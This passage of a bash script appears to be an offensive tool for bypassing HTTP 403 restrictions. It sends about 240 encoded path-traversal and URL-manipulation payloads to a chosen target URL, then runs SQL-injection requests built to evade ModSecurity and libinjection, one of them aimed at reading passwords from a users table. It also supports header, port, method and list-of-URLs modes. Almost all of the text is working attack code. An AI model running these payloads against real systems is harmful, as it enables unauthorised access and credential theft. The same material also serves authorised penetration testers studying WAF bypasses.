	do_req "${target}..%00;/" "Payload [ ..%00;/ ]:"
	do_req "${target}..%09" "Payload [ ..%09 ]:"
	do_req "${target}..%0d/;" "Payload [ ..%0d/; ]:"
	do_req "${target}..%0d;/" "Payload [ ..%0d;/ ]:"
	do_req "${target}..%5c/" "Payload [ ..%5c/ ]:"
	do_req "${target}..%ff/;" "Payload [ ..%ff/; ]:"
	do_req "${target}..%ff;/" "Payload [ ..%ff;/ ]:"
	do_req "${target}..;%00/" "Payload [ ..;%00/ ]:"
	do_req "${target}..;%0d/" "Payload [ ..;%0d/ ]:"
	do_req "${target}..;%ff/" "Payload [ ..;%ff/ ]:"
	do_req "${target}..;\\" "Payload [ ..\; ]:"
	do_req "${target}..;\;" "Payload [ ..;\; ]:"
	do_req "${target}..\;" "Payload [ ..\; ]:"
	do_req "${target}/%20#" "Payload [ /%20# ]:"
	do_req "${target}/%20%23" "Payload [ /%20%23 ]:"
	do_req "${target}/%252e%252e%252f/" "Payload [ /%252e%252e%252f/ ]:"
	do_req "${target}/%252e%252e%253b/" "Payload [ /%252e%252e%253b/ ]:"
	do_req "${target}/%252e%252f/" "Payload [ /%252e%252f/ ]:"
	do_req "${target}/%252e%253b/" "Payload [ /%252e%253b/ ]:"
	do_req "${target}/%252e/" "Payload [ /%252e/ ]:"
	do_req "${target}/%252f" "Payload [ /%252f ]:"
	do_req "${target}/%2e%2e" "Payload [ /%2e%2e ]:"
	do_req "${target}/%2e%2e%3b/" "Payload [ /%2e%2e%3b/ ]:"
	do_req "${target}/%2e%2e/" "Payload [ /%2e%2e/ ]:"
	do_req "${target}/%2e%2f/" "Payload [ /%2e%2f/ ]:"
	do_req "${target}/%2e%3b/" "Payload [ /%2e%3b/ ]:"
	do_req "${target}/%2e%3b//" "Payload [ /%2e%3b// ]:"
	do_req "${target}/%2e/" "Payload [ /%2e/ ]:"
	do_req "${target}/%2e//" "Payload [ /%2e// ]:"
	do_req "${target}/%2f" "Payload [ /%2f ]:"
	do_req "${target}/%3b/" "Payload [ /%3b/ ]:"
	do_req "${target}/.." "Payload [ /.. ]:"
	do_req "${target}/..%2f" "Payload [ /..%2f ]:"
	do_req "${target}/..%2f..%2f" "Payload [ /..%2f..%2f ]:"
	do_req "${target}/..%2f..%2f..%2f" "Payload [ /..%2f..%2f..%2f ]:"
	do_req "${target}/../" "Payload [ /../ ]:"
	do_req "${target}/../../" "Payload [ /../../ ]:"
	do_req "${target}/../../../" "Payload [ /../../../ ]:"
	do_req "${target}/../..//" "Payload [ /../..// ]:"
	do_req "${target}/../..//../" "Payload [ /../..//../ ]:"
	do_req "${target}/../..;/" "Payload [ /../..;/ ]:"
	do_req "${target}/.././../" "Payload [ /.././../ ]:"
	do_req "${target}/../.;/../" "Payload [ /../.;/../ ]:"
	do_req "${target}/..//" "Payload [ /..// ]:"
	do_req "${target}/..//../" "Payload [ /..//../ ]:"
	do_req "${target}/..//../../" "Payload [ /..//../../ ]:"
	do_req "${target}/..//..;/" "Payload [ /..//..;/ ]:"
	do_req "${target}/../;/" "Payload [ /../;/ ]:"
	do_req "${target}/../;/../" "Payload [ /../;/../ ]:"
	do_req "${target}/..;%2f" "Payload [ /..;%2f ]:"
	do_req "${target}/..;%2f..;%2f" "Payload [ /..;%2f..;%2f ]:"
	do_req "${target}/..;%2f..;%2f..;%2f" "Payload [ /..;%2f..;%2f..;%2f ]:"
	do_req "${target}/..;/../" "Payload [ /..;/../ ]:"
	do_req "${target}/..;/..;/" "Payload [ /..;/..;/ ]:"
	do_req "${target}/..;//" "Payload [ /..;// ]:"
	do_req "${target}/..;//../" "Payload [ /..;//../ ]:"
	do_req "${target}/..;//..;/" "Payload [ /..;//..;/ ]:"
	do_req "${target}/..;/;/" "Payload [ /..;/;/ ]:"
	do_req "${target}/..;/;/..;/" "Payload [ /..;/;/..;/ ]:"
	do_req "${target}/.//" "Payload [ /.// ]:"
	do_req "${target}/.;/" "Payload [ /.;/ ]:"
	do_req "${target}/.;//" "Payload [ /.;// ]:"
	do_req "${target}//.." "Payload [ //.. ]:"
	do_req "${target}//../../" "Payload [ //../../ ]:"
	do_req "${target}//..;" "Payload [ //..; ]:"
	do_req "${target}//./" "Payload [ //./ ]:"
	do_req "${target}//.;/" "Payload [ //.;/ ]:"
	do_req "${target}///.." "Payload [ ///.. ]:"
	do_req "${target}///../" "Payload [ ///../ ]:"
	do_req "${target}///..//" "Payload [ ///..// ]:"
	do_req "${target}///..;" "Payload [ ///..; ]:"
	do_req "${target}///..;/" "Payload [ ///..;/ ]:"
	do_req "${target}///..;//" "Payload [ ///..;// ]:"
	do_req "${target}//;/" "Payload [ //;/ ]:"
	do_req "${target}/;/" "Payload [ /;/ ]:"
	do_req "${target}/;//" "Payload [ /;// ]:"
	do_req "${target}/;x" "Payload [ /;x ]:"
	do_req "${target}/;x/" "Payload [ /;x/ ]:"
	do_req "${target}/x/../" "Payload [ /x/../ ]:"
	do_req "${target}/x/..//" "Payload [ /x/..// ]:"
	do_req "${target}/x/../;/" "Payload [ /x/../;/ ]:"
	do_req "${target}/x/..;/" "Payload [ /x/..;/ ]:"
	do_req "${target}/x/..;//" "Payload [ /x/..;// ]:"
	do_req "${target}/x/..;/;/" "Payload [ /x/..;/;/ ]:"
	do_req "${target}/x//../" "Payload [ /x//../ ]:"
	do_req "${target}/x//..;/" "Payload [ /x//..;/ ]:"
	do_req "${target}/x/;/../" "Payload [ /x/;/../ ]:"
	do_req "${target}/x/;/..;/" "Payload [ /x/;/..;/ ]:"
	do_req "${target};" "Payload [ ; ]:"
	do_req "${target};%09" "Payload [ ;%09 ]:"
	do_req "${target};%09.." "Payload [ ;%09.. ]:"
	do_req "${target};%09..;" "Payload [ ;%09..; ]:"
	do_req "${target};%09;" "Payload [ ;%09; ]:"
	do_req "${target};%2F.." "Payload [ ;%2F.. ]:"
	do_req "${target};%2f%2e%2e" "Payload [ ;%2f%2e%2e ]:"
	do_req "${target};%2f%2e%2e%2f%2e%2e%2f%2f" "Payload [ ;%2f%2e%2e%2f%2e%2e%2f%2f ]:"
	do_req "${target};%2f%2f/../" "Payload [ ;%2f%2f/../ ]:"
	do_req "${target};%2f.." "Payload [ ;%2f.. ]:"
	do_req "${target};%2f..%2f%2e%2e%2f%2f" "Payload [ ;%2f..%2f%2e%2e%2f%2f ]:"
	do_req "${target};%2f..%2f..%2f%2f" "Payload [ ;%2f..%2f..%2f%2f ]:"
	do_req "${target};%2f..%2f/" "Payload [ ;%2f..%2f/ ]:"
	do_req "${target};%2f..%2f/..%2f" "Payload [ ;%2f..%2f/..%2f ]:"
	do_req "${target};%2f..%2f/../" "Payload [ ;%2f..%2f/../ ]:"
	do_req "${target};%2f../%2f..%2f" "Payload [ ;%2f../%2f..%2f ]:"
	do_req "${target};%2f../%2f../" "Payload [ ;%2f../%2f../ ]:"
	do_req "${target};%2f..//..%2f" "Payload [ ;%2f..//..%2f ]:"
	do_req "${target};%2f..//../" "Payload [ ;%2f..//../ ]:"
	do_req "${target};%2f..///" "Payload [ ;%2f../// ]:"
	do_req "${target};%2f..///;" "Payload [ ;%2f..///; ]:"
	do_req "${target};%2f..//;/" "Payload [ ;%2f..//;/ ]:"
	do_req "${target};%2f..//;/;" "Payload [ ;%2f..//;/; ]:"
	do_req "${target};%2f../;//" "Payload [ ;%2f../;// ]:"
	do_req "${target};%2f../;/;/" "Payload [ ;%2f../;/;/ ]:"
	do_req "${target};%2f../;/;/;" "Payload [ ;%2f../;/;/; ]:"
	do_req "${target};%2f..;///" "Payload [ ;%2f..;/// ]:"
	do_req "${target};%2f..;//;/" "Payload [ ;%2f..;//;/ ]:"
	do_req "${target};%2f..;/;//" "Payload [ ;%2f..;/;// ]:"
	do_req "${target};%2f/%2f../" "Payload [ ;%2f/%2f../ ]:"
	do_req "${target};%2f//..%2f" "Payload [ ;%2f//..%2f ]:"
	do_req "${target};%2f//../" "Payload [ ;%2f//../ ]:"
	do_req "${target};%2f//..;/" "Payload [ ;%2f//..;/ ]:"
	do_req "${target};%2f/;/../" "Payload [ ;%2f/;/../ ]:"
	do_req "${target};%2f/;/..;/" "Payload [ ;%2f/;/..;/ ]:"
	do_req "${target};%2f;//../" "Payload [ ;%2f;//../ ]:"
	do_req "${target};%2f;/;/..;/" "Payload [ ;%2f;/;/..;/ ]:"
	do_req "${target};/%2e%2e" "Payload [ ;/%2e%2e ]:"
	do_req "${target};/%2e%2e%2f%2f" "Payload [ ;/%2e%2e%2f%2f ]:"
	do_req "${target};/%2e%2e%2f/" "Payload [ ;/%2e%2e%2f/ ]:"
	do_req "${target};/%2e%2e/" "Payload [ ;/%2e%2e/ ]:"
	do_req "${target};/%2e." "Payload [ ;/%2e. ]:"
	do_req "${target};/%2f%2f../" "Payload [ ;/%2f%2f../ ]:"
	do_req "${target};/%2f/..%2f" "Payload [ ;/%2f/..%2f ]:"
	do_req "${target};/%2f/../" "Payload [ ;/%2f/../ ]:"
	do_req "${target};/.%2e" "Payload [ ;/.%2e ]:"
	do_req "${target};/.%2e/%2e%2e/%2f" "Payload [ ;/.%2e/%2e%2e/%2f ]:"
	do_req "${target};/.." "Payload [ ;/.. ]:"
	do_req "${target};/..%2f" "Payload [ ;/..%2f ]:"
	do_req "${target};/..%2f%2f../" "Payload [ ;/..%2f%2f../ ]:"
	do_req "${target};/..%2f..%2f" "Payload [ ;/..%2f..%2f ]:"
	do_req "${target};/..%2f/" "Payload [ ;/..%2f/ ]:"
	do_req "${target};/..%2f//" "Payload [ ;/..%2f// ]:"
	do_req "${target};/../" "Payload [ ;/../ ]:"
	do_req "${target};/../%2f/" "Payload [ ;/../%2f/ ]:"
	do_req "${target};/../../" "Payload [ ;/../../ ]:"
	do_req "${target};/../..//" "Payload [ ;/../..// ]:"
	do_req "${target};/.././../" "Payload [ ;/.././../ ]:"
	do_req "${target};/../.;/../" "Payload [ ;/../.;/../ ]:"
	do_req "${target};/..//" "Payload [ ;/..// ]:"
	do_req "${target};/..//%2e%2e/" "Payload [ ;/..//%2e%2e/ ]:"
	do_req "${target};/..//%2f" "Payload [ ;/..//%2f ]:"
	do_req "${target};/..//../" "Payload [ ;/..//../ ]:"
	do_req "${target};/..///" "Payload [ ;/../// ]:"
	do_req "${target};/../;/" "Payload [ ;/../;/ ]:"
	do_req "${target};/../;/../" "Payload [ ;/../;/../ ]:"
	do_req "${target};/..;" "Payload [ ;/..; ]:"
	do_req "${target};/.;." "Payload [ ;/.;. ]:"
	do_req "${target};//%2f../" "Payload [ ;//%2f../ ]:"
	do_req "${target};//.." "Payload [ ;//.. ]:"
	do_req "${target};//../../" "Payload [ ;//../../ ]:"
	do_req "${target};///.." "Payload [ ;///.. ]:"
	do_req "${target};///../" "Payload [ ;///../ ]:"
	do_req "${target};///..//" "Payload [ ;///..// ]:"
	do_req "${target};x" "Payload [ ;x ]:"
	do_req "${target};x/" "Payload [ ;x/ ]:"
	do_req "${target};x;" "Payload [ ;x; ]:"
	do_req "${target}&" "Payload [ & ]:"
	do_req "${target}%" "Payload [ % ]:"
	do_req "${target}%09" "Payload [ %09 ]:"
	do_req "${target}../" "Payload [ ../ ]:"
	do_req "${target}..%2f" "Payload [ ../%2f ]:"
	do_req "${target}.././" "Payload [ .././ ]:"
	do_req "${target}..%00/" "Payload [ ..%00/ ]:"
	do_req "${target}..%0d/" "Payload [ ..%0d/ ]:"
	do_req "${target}..%5c" "Payload [ ..%5c ]:"
	do_req "${target}..\\" "Payload [ ..\ ]:"
	do_req "${target}..%ff" "Payload [ ..%ff/ ]:"
	do_req "${target}%2e%2e%2f" "Payload [ %2e%2e%2f ]:"
	do_req "${target}.%2e/" "Payload [ .%2e/ ]:"
	do_req "${target}%3f" "Payload [ %3f ]:"
	do_req "${target}%26" "Payload [ %26 ]:"
	do_req "${target}%23" "Payload [ %23 ]:"
	do_req "${target}%2e" "Payload [ %2e ]:"
	do_req "${target}/." "Payload [ /. ]:"
	do_req "${target}?" "Payload [ ? ]:"
	do_req "${target}??" "Payload [ ?? ]:"
	do_req "${target}???" "Payload [ ??? ]:"
	do_req "${target}//" "Payload [ // ]:"
	do_req "${target}/./" "Payload [ /./ ]:"
	do_req "${target}.//./" "Payload [ .//./ ]:"
	do_req "${target}//?anything" "Payload [ //?anything ]:"
	do_req "${target}#" "Payload [ # ]:"
	do_req "${target}/" "Payload [ / ]:"
	do_req "${target}/.randomstring" "Payload [ /.randomstring ]:"
	do_req "${target}..;/" "Payload [ ..;/ ]:"
	do_req "${target}.html" "Payload [ .html ]:"
	do_req "${target}%20/" "Payload [ %20/ ]:"
	do_req "${target}/%20${path}%20/" "Payload [ %20${path}%20/ ]:"
	do_req "${target}.json" "Payload [ .json ]:"
	do_req "${target}\..\.\\" "Payload [ \..\.\ ]:"
	do_req "${target}/*" "Payload [ /* ]:"
	do_req "${target}./." "Payload [ ./. ]:"
	do_req "${target}/*/" "Payload [ /*/ ]:"
	do_req "${target}/..;/" "Payload [ /..;/ ]:"
	do_req "${target}/%2e/${path}" "Payload [ %2e/${path} ]:"
	do_req "${target}/%2e/" "Payload [ /%2e/ ]:"
	do_req "${target}//." "Payload [ //. ]:"
	do_req "${target}////" "Payload [ //// ]:"
	do_req "${target}/../" "Payload [ /../ ]:"
	do_req "${target}/;${path}/" "Payload [ ;${path}/ ]:"
}

function SQLi_libinjection(){
	echo -e ${blue}"---------------------------------------"${end}
	echo -e ${cyan}"[+] Mod_Security & libinjection Bypass "${end}
	echo -e ${blue}"---------------------------------------"${end}
	
	echo -n "Payload [ ' or 1.e(\")=' ]:"
	code=$(curl -k -s -o /dev/null -i -w 'Status: ''%{http_code}',' Length : '"%{size_download}\n" "${CURL_EXTRA[@]}" "${target}/'%20or%201.e(%22)%3D'" -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.162 Safari/537.36")
	payload=$(printf "╭$(printf '%.0s─' $(seq "$((${termwidth} - 2))"))╮\n${cyan} ╰─> PAYLOAD${end} : ${green}curl -k -s '${target}/'%%%%20or%%%%201.e(%%%%22)%%%%3D' -H 'User-Agent: Mozilla/5.0'\n${end}╰$(printf '%.0s─' $(seq "$((`tput cols` - 2))"))╯\n")
	print

	echo -n "Payload [ 1.e(ascii ]:"
	code=$(curl -k -s -o /dev/null -i -w 'Status: ''%{http_code}',' Length : '"%{size_download}\n" "${CURL_EXTRA[@]}" "${target}/1.e(ascii" -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.162 Safari/537.36")
	payload=$(printf "╭$(printf '%.0s─' $(seq "$((${termwidth} - 2))"))╮\n${cyan} ╰─> PAYLOAD${end} : ${green}curl -k -s '${target}/1.e(ascii' -H 'User-Agent: Mozilla/5.0'\n${end}╰$(printf '%.0s─' $(seq "$((`tput cols` - 2))"))╯\n")
	print

	echo -n "Payload [ 1.e(substring( ]:"
	code=$(curl -k -s -o /dev/null -i -w 'Status: ''%{http_code}',' Length : '"%{size_download}\n" "${CURL_EXTRA[@]}" "${target}/1.e(substring(" -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.162 Safari/537.36")
	payload=$(printf "╭$(printf '%.0s─' $(seq "$((${termwidth} - 2))"))╮\n${cyan} ╰─> PAYLOAD${end} : ${green}curl -k -s '${target}/1.e(substring(' -H 'User-Agent: Mozilla/5.0'\n${end}╰$(printf '%.0s─' $(seq "$((`tput cols` - 2))"))╯\n")
	print

	echo -n "Payload [ 1.e(ascii 1.e(substring(...) = 70 or'1'='2 ]:"
	code=$(curl -k -s -o /dev/null -i -w 'Status: ''%{http_code}',' Length : '"%{size_download}\n" "${CURL_EXTRA[@]}" "${target}/1.e(ascii%201.e(substring(1.e(select%20password%20from%20users%20limit%201%201.e%2C1%201.e)%201.e%2C1%201.e%2C1%201.e)1.e)1.e)%20%3D%2070%20or'1'%3D'2'" -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.162 Safari/537.36")
	payload=$(printf "╭$(printf '%.0s─' $(seq "$((${termwidth} - 2))"))╮\n${cyan} ╰─> PAYLOAD${end} : ${green}curl -k -s '${target}/1.e(ascii...' -H 'User-Agent: Mozilla/5.0'\n${end}╰$(printf '%.0s─' $(seq "$((`tput cols` - 2))"))╯\n")
	print
}

function 403bypass(){ 
	Header_Bypass
	Protocol_Bypass
	Port_Bypass
	HTTP_Method_Bypass
	URL_Encode_Bypass
	SQLi_libinjection
}

function process_target(){
    target="$1"
    path=$(echo "$target" | cut -d "/" -f4- )
    domain=$(echo "$target" | cut -d "/" -f3)

    echo -e "\n${bluebg}[*] Testing Target: ${target}${end}"

    if [ "${mode}" == 'header' ];then
            Header_Bypass
    elif [ "${mode}" == 'proto' ];then
            Protocol_Bypass
    elif [ "${mode}" == 'port' ];then
            Port_Bypass
    elif [ "${mode}" == 'HTTPmethod' ];then
            HTTP_Method_Bypass
    elif [ "${mode}" == 'encode' ];then
            URL_Encode_Bypass
    elif [ "${mode}" == 'sqli' ];then
            SQLi_libinjection
    elif [ "${mode}" == 'exploit' ];then
            403bypass
    fi
}

function prg(){
	set +u
	while :;do
		case $1 in
			'-u'|'--url')
					target="$2"
					shift
					;;
            '-l'|'--list')
                    url_list="$2"
                    shift
                    ;;
			'-c'|'--cookie')
					custom_cookie="$2"
					shift
					;;
			'-H'|'--add-header')
					custom_headers+=("$2")
					shift
					;;
			## modes
			'--header')
				mode='header'
				;;
			'--protocol')
				mode='proto'
				;;
			'--port')
				mode='port'
				;;
			'--HTTPmethod')
				mode='HTTPmethod'
				;;
			'--encode')
				mode='encode'
				;;
			'--exploit')
				mode='exploit'
				;;
			'--SQLi')
				mode='sqli'
				;;
			'-h'|'--help')
					usage
					exit 0
					;;
			"")
					shift
					break
					;;
			*)
				 		 echo "Error: unknown argument: $1"
                         usage
                         exit 127
                         ;;
		esac
		shift
	done

	if [[ -z "${target}" ]] && [[ -z "${url_list}" ]];then
        printf "\n[${red}!${end}] ${yellow}No URL (-u) or List (-l) provided. Make sure you go through the usage/help${end}\n\n"
        usage
        exit 127
    fi
	if [[ -z "${mode}" ]];then
        printf "\n[${red}!${end}] ${yellow}No mode given. Make sure you go through the usage/help${end}\n\n"
        usage
        exit 127
    fi

	# Build the CURL_EXTRA array after all args are parsed
	build_curl_extra

	# Show what extra args are being used
	if [[ ${#CURL_EXTRA[@]} -gt 0 ]]; then
		echo -e "\n${cyan}[*] Injecting custom headers/cookies into all requests:${end}"
		for ((i=0; i<${#CURL_EXTRA[@]}; i+=2)); do
			echo -e "    ${green}${CURL_EXTRA[$i]} ${CURL_EXTRA[$((i+1))]}${end}"
		done
		echo ""
	fi

    banner

    # Process list if provided, otherwise single target
    if [[ -n "${url_list}" ]]; then
        if [[ ! -f "${url_list}" ]]; then
            echo -e "${red}Error: File not found: ${url_list}${end}"
            exit 1
        fi
        while IFS= read -r line; do
            # Skip empty lines
            [[ -z "$line" ]] && continue
            process_target "$line"
        done < "${url_list}"
    else
        process_target "${target}"
    fi

    exit 0
}

prg "$@"
tput sgr0
